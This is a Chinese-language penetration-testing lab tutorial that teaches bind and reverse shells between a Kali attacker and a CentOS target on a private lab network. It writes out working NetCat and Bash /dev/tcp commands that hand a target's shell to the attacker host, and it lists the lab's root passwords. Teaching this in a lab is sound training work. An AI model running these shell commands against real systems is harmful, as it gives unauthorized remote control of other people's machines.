---
title: "NC 反弹 shell"
date: 2026-01-25T09:00:00+08:00
categories: ["网络攻防"]
tags: ["网络攻防", "反弹Shell"]
description: "通过学习如何使用NetCat工具弹shell，实现操控目标主机。"
---

## 【实验目的】

通过学习如何使用NetCat工具弹shell，实现操控目标主机。

## 【知识点】

NetCat工具。

## 【实验原理】

1. NetCat反弹shell
   NetCat是一款非常出名的网络工具，简称NC，有渗透测试中的“瑞士军刀”之称，通过NC操纵TCP/UDP协议，实现反弹shell、端口转发等功能。NC有多个版本，不同版本支持的命令不同，所以在使用之前先确认NC的版本。
   正向连接是指攻击端连接目标主机，使用条件为：攻击端能访问目标主机、目标主机不能访问攻击端。正向连接是将攻击端的shell弹到目标主机。
   反向连接是指目标主机连接攻击端，使用条件为：攻击端无法访问目标主机、目标主机可以访问攻击端。反向连接是将目标主机的shell弹到攻击端。在实战中反向连接使用较多。
2. Bash反弹shell
   shell是人与内核产生交互的翻译官，Bash是Linux默认使用的shell，所以也可使用Bash反弹shell。

## 【实验设备】

- 主机终端：kali2020主机*1台、CentOS7主机*1台。

## 【软件工具】

NC版本：kali中为traditional，CentOS7中为ncat。

## 【实验拓扑】

实验拓扑如图所示。

![NC 反弹 shell：【实验拓扑】 配图 1](/images/security/sec-1d716b07e93b.webp)

## 【实验思路】

1. NC正向弹shell。
2. NC反向弹shell。
3. Bash弹shell。

## 【实验步骤】

### 1. NC正向连接shell

前提：攻击端可以访问目标主机、目标主机不能访问攻击端。

#### （1） 登录拓扑图右侧的目标主机，用户名/密码：root/com.1234。初始界面如图所示

![NC 反弹 shell：（1） 登录拓扑图右侧的目标主机，用户名/密码：root/com.1234。初始界面如图所示 …](/images/security/sec-2fb8b2a85136.webp)

#### （2） 执行命令systemctl start firewalld，启动防火墙。执行命令firewall-cmd --permanent --add-port=7777/tcp，配置防火墙，开放7777端口。执行命令firewall-cmd --reload，重启防火墙，使策略生效，如图所示。

![NC 反弹 shell：（2） 执行命令systemctl start firewalld，启动防火墙。执行命令fir…](/images/security/sec-2e172479b967.webp)

#### （3） 执行命令nc -lvvp 7777 -e /bin/bash

> 命令解释：
> l：使用监听模式，监控传入的信息；v：显示指令执行过程细节；p：指定本地端口；e：将传入的信息以命令执行），监听本地7777端口，如图所示。

![NC 反弹 shell：（3） 执行命令nc -lvvp 7777 -e /bin/bash 配图 4](/images/security/sec-4fdd6580a801.webp)

#### （4） 登录拓扑图左侧的攻击端主机，用户名/密码：root/com.1234。右击桌面空白处，单击快捷菜单中的Open Terminal Here选项，打开终端，如图所示。

![NC 反弹 shell：（4） 登录拓扑图左侧的攻击端主机，用户名/密码：root/com.1234。右击桌面空白处…](/images/security/sec-6beac2af503f.webp)

#### （5） 执行命令nc 192.168.122.17 7777，连接目标主机的7777端口，显示连接成功后就获得了目标主机的shell。可以直接执行whoami、ifconfig等命令进行验证，如图所示。

![NC 反弹 shell：（5） 执行命令nc 192.168.122.17 7777，连接目标主机的7777端口，显示…](/images/security/sec-264c18de2c7f.webp)

### 2. NC反向连接shell

前提：目标主机处于内网，攻击端无法访问目标主机，目标主机可以访问攻击端。
退出上一实验，重新申请环境。

#### （1） 登录拓扑图左侧的攻击端主机，在终端中执行命令nc -lvvp 5555，监听本地5555端口，如图所示。

![NC 反弹 shell：（1） 登录拓扑图左侧的攻击端主机，在终端中执行命令nc -lvvp 5555，监听本地555…](/images/security/sec-1db1263d66ff.webp)

#### （2） 登录拓扑图右侧的目标主机，执行命令nc -e /bin/bash 192.168.122.16 5555，反弹shell（如果目标主机是windows系统，将/bin/bash换成cmd.exe的绝对路径即可），如图所示。

![NC 反弹 shell：（2） 登录拓扑图右侧的目标主机，执行命令nc -e /bin/bash 192.168.12…](/images/security/sec-c802cefb1c23.webp)

#### （3） 反弹成功后在攻击端就可使用shell执行whoami、ifconfig等命令，如图所示。

![NC 反弹 shell：（3） 反弹成功后在攻击端就可使用shell执行whoami、ifconfig等命令，如图所示…](/images/security/sec-44af7e40c62c.webp)

### 3. Bash反弹shell

退出上一实验，重新申请环境。

#### （1） 进入攻击端，在终端中执行命令nc -lvvp 7777，监听本地7777端口，如图所示。

![NC 反弹 shell：（1） 进入攻击端，在终端中执行命令nc -lvvp 7777，监听本地7777端口，如图所示…](/images/security/sec-49d1a0b9f64e.webp)

#### （2） 进入目标主机，在终端中执行命令bash -i >& /dev/tcp/192.168.122.16/7777 0>&1，反弹shell，如图所示。

> 命令解释：
> -i，获取一个交互式的shell；>&，把输入重定向；/dev/tcp/ip/port，这是一个特殊的文件，可将其看做一个设备，但访问这个文件的位置，是不存在的，若是在一方监听端口的情况下对这个文件进行读写，就能实现监听端口的服务器的socket通信；0>&1，把前面的输入重定向给了输出。
> 那么整条命令的含义就是：一个交互性的shell把输入内容通过socket重定向给了远端服务器的端口，远端服务器的输入又重定向给了输出，这样就实现了一个远程交互shell。

![NC 反弹 shell：（2） 进入目标主机，在终端中执行命令bash -i & /dev/tcp/192.168.1…](/images/security/sec-471c7bfe287f.webp)

#### （3） Shell反弹成功后即可在攻击端运行命令，可发现命令提示符发生改变，执行命令ifconfig，结果为目标主机的ip地址192.168.122.17，如图所示。

![NC 反弹 shell：（3） Shell反弹成功后即可在攻击端运行命令，可发现命令提示符发生改变，执行命令ifcon…](/images/security/sec-49b8e56db027.webp)
